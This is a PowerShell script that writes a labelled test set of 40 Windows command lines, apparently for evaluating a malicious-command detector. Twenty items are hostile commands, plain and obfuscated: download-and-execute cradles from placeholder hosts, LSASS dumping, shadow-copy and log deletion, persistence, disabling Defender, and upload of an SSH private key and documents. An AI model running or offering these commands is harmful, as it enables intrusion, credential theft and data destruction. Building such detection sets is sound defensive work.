# Writes commands.jsonl: 40 labeled Windows command lines. Every URL and address is non-functional
# (192.0.2.0/24 and 203.0.113.0/24 are reserved for documentation, example.com is reserved). "group" says why an
# item is in the set: plain and evasive malicious use, ordinary and look-alike administrative use.
function Enc([string] $script) { [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($script)) }

$cradle = "IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/a.ps1')"
$items = @(
  # Suspicious, plain: the textbook forms.
  ,@('s01', 'suspicious', 'plain',   "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand $(Enc $cradle)")
  ,@('s02', 'suspicious', 'plain',   "powershell -c `"$cradle`"")
  ,@('s03', 'suspicious', 'plain',   'certutil.exe -urlcache -split -f http://192.0.2.10/p.exe C:\Users\Public\p.exe')
  ,@('s04', 'suspicious', 'plain',   'mshta.exe http://192.0.2.10/run.hta')
  ,@('s05', 'suspicious', 'plain',   'regsvr32.exe /s /n /u /i:http://192.0.2.10/file.sct scrobj.dll')
  ,@('s06', 'suspicious', 'plain',   'bitsadmin /transfer job /download /priority high http://192.0.2.10/u.exe C:\Users\Public\u.exe')
  ,@('s07', 'suspicious', 'plain',   'vssadmin.exe delete shadows /all /quiet')
  ,@('s08', 'suspicious', 'plain',   'wevtutil cl Security')
  ,@('s09', 'suspicious', 'plain',   'net user support_svc P@ssw0rd123 /add && net localgroup administrators support_svc /add')
  ,@('s10', 'suspicious', 'plain',   'rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Users\Public\l.dmp full')
  # Suspicious, evasive: same intent, written to slip past simple patterns.
  ,@('s11', 'suspicious', 'evasive', "pwsh -nop -w 1 -e $(Enc $cradle)")
  ,@('s12', 'suspicious', 'evasive', 'cmd /c c^e^r^t^u^t^i^l -url^cache -sp^lit -f http://192.0.2.10/p.e^xe %TEMP%\p.exe')
  ,@('s13', 'suspicious', 'evasive', 'powershell -c "$u=''http://192.0.2.10/''+''b.ps1''; & ([scriptblock]::Create((iwr $u -UseBasicParsing).Content))"')
  ,@('s14', 'suspicious', 'evasive', 'wmic process call create "powershell -w hidden -c iwr http://192.0.2.10/x -OutFile $env:TEMP\x.exe; Start-Process $env:TEMP\x.exe"')
  ,@('s15', 'suspicious', 'evasive', 'schtasks /create /tn "MicrosoftEdgeUpdateTaskCore" /tr "C:\Users\Public\Libraries\edge.exe" /sc onlogon /rl highest /f')
  ,@('s16', 'suspicious', 'evasive', 'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v WindowsDefenderUpdate /t REG_SZ /d "C:\Users\Public\Libraries\wdupdate.exe" /f')
  ,@('s17', 'suspicious', 'evasive', 'bcdedit /set {default} recoveryenabled No & bcdedit /set {default} bootstatuspolicy ignoreallfailures')
  ,@('s18', 'suspicious', 'evasive', 'curl.exe -s -X POST -F "f=@C:\Users\dev\.ssh\id_ed25519" https://203.0.113.50/upload')
  ,@('s19', 'suspicious', 'evasive', 'powershell -c "Compress-Archive $env:USERPROFILE\Documents C:\Users\Public\d.zip; Invoke-RestMethod -Method Put -InFile C:\Users\Public\d.zip https://203.0.113.50/d"')
  ,@('s20', 'suspicious', 'evasive', 'Set-MpPreference -DisableRealtimeMonitoring $true -ExclusionPath C:\Users\Public')
  # Benign, ordinary: everyday development and administration.
  ,@('b01', 'benign', 'ordinary',    'dotnet build -c Release src\Contoso.Billing.sln')
  ,@('b02', 'benign', 'ordinary',    'git clone https://github.com/dotnet/runtime.git')
  ,@('b03', 'benign', 'ordinary',    'npm ci --no-audit --no-fund')
  ,@('b04', 'benign', 'ordinary',    'winget upgrade --all --silent')
  ,@('b05', 'benign', 'ordinary',    'robocopy C:\Projects D:\Backup\Projects /MIR /R:1 /W:1 /LOG:D:\Backup\robocopy.log')
  ,@('b06', 'benign', 'ordinary',    'Get-ChildItem -Path C:\Logs -Filter *.log | Where-Object LastWriteTime -lt (Get-Date).AddDays(-30) | Remove-Item')
  ,@('b07', 'benign', 'ordinary',    'ipconfig /flushdns')
  ,@('b08', 'benign', 'ordinary',    'sc query wuauserv')
  ,@('b09', 'benign', 'ordinary',    'docker compose up -d --build')
  ,@('b10', 'benign', 'ordinary',    'Test-NetConnection sql01.contoso.local -Port 1433')
  # Benign, look-alike: legitimate uses of the tools attackers also use.
  ,@('b11', 'benign', 'lookalike',   'certutil -hashfile C:\Downloads\installer.msi SHA256')
  ,@('b12', 'benign', 'lookalike',   'bitsadmin /list /allusers /verbose')
  ,@('b13', 'benign', 'lookalike',   'wevtutil qe Security /c:20 /rd:true /f:text')
  ,@('b14', 'benign', 'lookalike',   'vssadmin list shadows')
  ,@('b15', 'benign', 'lookalike',   'schtasks /create /tn "Nightly backup" /tr "powershell.exe -NoProfile -File C:\Scripts\backup.ps1" /sc daily /st 02:00')
  ,@('b16', 'benign', 'lookalike',   'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v OneDrive /t REG_SZ /d "\"C:\Program Files\Microsoft OneDrive\OneDrive.exe\" /background" /f')
  ,@('b17', 'benign', 'lookalike',   "powershell.exe -NoProfile -NonInteractive -EncodedCommand $(Enc 'Get-Service -Name Spooler | Select-Object Status')")
  ,@('b18', 'benign', 'lookalike',   'rundll32.exe printui.dll,PrintUIEntry /in /n "\\print01\Floor2-Color"')
  ,@('b19', 'benign', 'lookalike',   'Invoke-WebRequest -Uri https://dot.net/v1/dotnet-install.ps1 -OutFile dotnet-install.ps1')
  ,@('b20', 'benign', 'lookalike',   'net localgroup "Remote Desktop Users" CONTOSO\helpdesk /add')
)
$lines = foreach ($i in $items) { [ordered]@{ id = $i[0]; label = $i[1]; group = $i[2]; command = $i[3] } | ConvertTo-Json -Compress }
[IO.File]::WriteAllLines((Join-Path $PSScriptRoot 'commands.jsonl'), [string[]] $lines, (New-Object Text.UTF8Encoding($false)))
"wrote $($lines.Count) items"
